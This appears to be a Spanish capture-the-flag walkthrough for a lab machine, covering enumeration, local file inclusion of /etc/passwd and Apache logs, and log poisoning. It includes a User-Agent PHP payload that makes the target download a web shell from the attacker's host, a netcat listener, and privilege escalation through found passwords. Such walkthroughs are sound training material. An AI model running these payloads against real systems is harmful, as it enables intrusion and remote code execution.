![veneno](https://github.com/user-attachments/assets/9bd761b0-3a48-4e61-9d8f-02e7f527ecbf)

Empezamos realizando un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 172.17.0.2**


<img width="292" alt="image" src="https://github.com/user-attachments/assets/070ea1c5-09ae-436d-ac98-a89817eb123a" />


Como vemos el puerto **80** vamos a realizar un **gobuster dir -u http://17.0.1.2  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip,jpg,png**


<img width="471" alt="image" src="https://github.com/user-attachments/assets/4a53c65d-3bc6-4d29-a7f2-6e997cf9682d" />


Como tenemos un **uploads**, y un **problem.php**, que es una página con el mismo front que la index


<img width="496" alt="image" src="https://github.com/user-attachments/assets/fceb908b-d4ed-454d-b95c-0fccb120ffad" />
<img width="833" alt="image" src="https://github.com/user-attachments/assets/c672187e-1266-4d53-b7e6-885e08485b3d" />


Tras analizarla y no encontrar nada, al directorio **problems.php** le aplicaremos un WFUZZ, **wfuzz -c --hc=404,400,301 --hl=363 -w /usr/share/seclists/Discovery/Web-Content/big.txt -u "http://172.17.0.2/problems.php?FUZZ"** 


<img width="482" alt="image" src="https://github.com/user-attachments/assets/2d3c93d3-3a1e-4213-9642-6d9a5d1706ca" />


Como vemos si lo usamos en la **url** junto a un **LFI** , **http://172.17.0.2/problems.php?backdoor=../../../../../../../../etc/passwd** obtenemos el archivo, lo cual ya sabemos que usuarios existen.


<img width="527" alt="image" src="https://github.com/user-attachments/assets/893df3a9-6714-42ab-ad75-8aea5fb0967d" />


Ahora bien, tras probar varios ataques, hemos podido encontrar que la debilidad de esta máquina es que podemos ver sus **error.log**, para verlos tenemos que hacer lo siguiente **http://172.17.0.2/problems.php?backdoor=/var/www/apache2/error.log**


<img width="956" alt="image" src="https://github.com/user-attachments/assets/e06bf893-1f14-4a23-89ef-d56451898270" />


Entonces el ataque lo haremos usando **curl -i -v 172.17.0.2 -A "< ? php system('curl 172.17.0.1:1112/shell.php -o /var/www/html/uploads/shell.php') ; ?> "** , de esta manera con el **-i** veremos las cabeceras, con el **-v** devuelve si da error o no, y el **-A** que lo incluya en el **USER-AGENT**.


<img width="473" alt="image" src="https://github.com/user-attachments/assets/862e02b0-63f5-4ca4-a6af-95587a4afda5" />


Tras enviarlo, y recibir por shell la ventana anterior, tenemos que refrescar nuestra ventana de **error.log** y debe darnos esto(teneis que refrescar tantas veces hasta que se complete el envio)


<img width="959" alt="image" src="https://github.com/user-attachments/assets/af310841-99ea-4bc1-9e7b-286cb771abc1" />


Una vez completo en el directorio **uploads** debe estar vuestra **shell**


<img width="335" alt="image" src="https://github.com/user-attachments/assets/453dd2e1-1ec6-4a23-9300-37814556a5ca" />


Ahora ponemos en escucha nuestra máquina con **nc -lvnp 1234** 


<img width="574" alt="image" src="https://github.com/user-attachments/assets/5a1b9a3f-7ea9-408c-87c4-5257bf117322" />


ahora nos queda pinchar sobre la **shell** y ya habremos ganado acceso a la máquina.


<img width="575" alt="image" src="https://github.com/user-attachments/assets/331b8f73-1c1f-493f-827b-c8341c8b1af5" />


En este directorio encontramos **antiguo_y_fuerte.txt**, y al abrirlo encontramos el siguiente mensaje 


<img width="575" alt="image" src="https://github.com/user-attachments/assets/f694681d-c13e-4ff5-8917-bfd2d523928f" />


Al seguir buscando, encontre un archivo **viejuno**, en el directorio **/usr/share/**


<img width="364" alt="image" src="https://github.com/user-attachments/assets/51db9e01-f572-4f78-97b0-0d617488f474" />


Dentro del directorio encontramos **inhackeable_pass.txt** 


<img width="667" alt="image" src="https://github.com/user-attachments/assets/c3fffc70-3702-411e-9188-76aaa211411b" />


Y dentro del archivo, vemos lo siguiente.


<img width="667" alt="image" src="https://github.com/user-attachments/assets/5c1f3729-aa78-44bd-8669-e256e7f4b05b" />


Entramos con el usuario **Carlos**, **su Carlos**


<img width="570" alt="image" src="https://github.com/user-attachments/assets/3c7883a1-3ca7-4727-b7e4-ae0d9e036134" />


Encontramos en el **/home/carlos/**


<img width="470" alt="image" src="https://github.com/user-attachments/assets/c58e55ef-54a9-4a60-a6f6-185bb362778f" />


Ahora debemos buscar en cada carpeta el contenido, para ello usamos este script **du -sb * | awk '$1 != 4096 && $1 > 0 {print $2}'**
el script busca archivos dentro de las carpetas o aquella carpeta que no esté vacia, dando como resultado el siguiente captura, donde ademas encontramos un archivo oculto.


<img width="570" alt="image" src="https://github.com/user-attachments/assets/cc8af6e8-2bbf-4907-9ce8-60d74da162d6" />


Ahora ponemos la máquina victima a compartir este recurso


<img width="570" alt="image" src="https://github.com/user-attachments/assets/29eb0e80-25cb-4bbd-9c27-511aab3eccb5" />



Y nos lo descargamos en nuestra kali **wget 172.17.0.2/.toor.jpg**


<img width="470" alt="image" src="https://github.com/user-attachments/assets/5ff63877-59f3-4b4f-8227-e4b7594b82da" />


lo exáminamos con **exiftool**, **exiftool .toor.jpg**, donde obtendremos una posible contraseña


<img width="326" alt="image" src="https://github.com/user-attachments/assets/7bfd3833-f91b-4558-90f9-f751562ac752" />
<img width="399" alt="image" src="https://github.com/user-attachments/assets/8e71428e-042e-42a7-bfb6-e7c38dd898c5" />


Ahora nos logeamos como **root** con la contraseña encontrada 


<img width="772" alt="image" src="https://github.com/user-attachments/assets/cabfae86-5c6d-43a9-8614-efaf712ffe96" />
















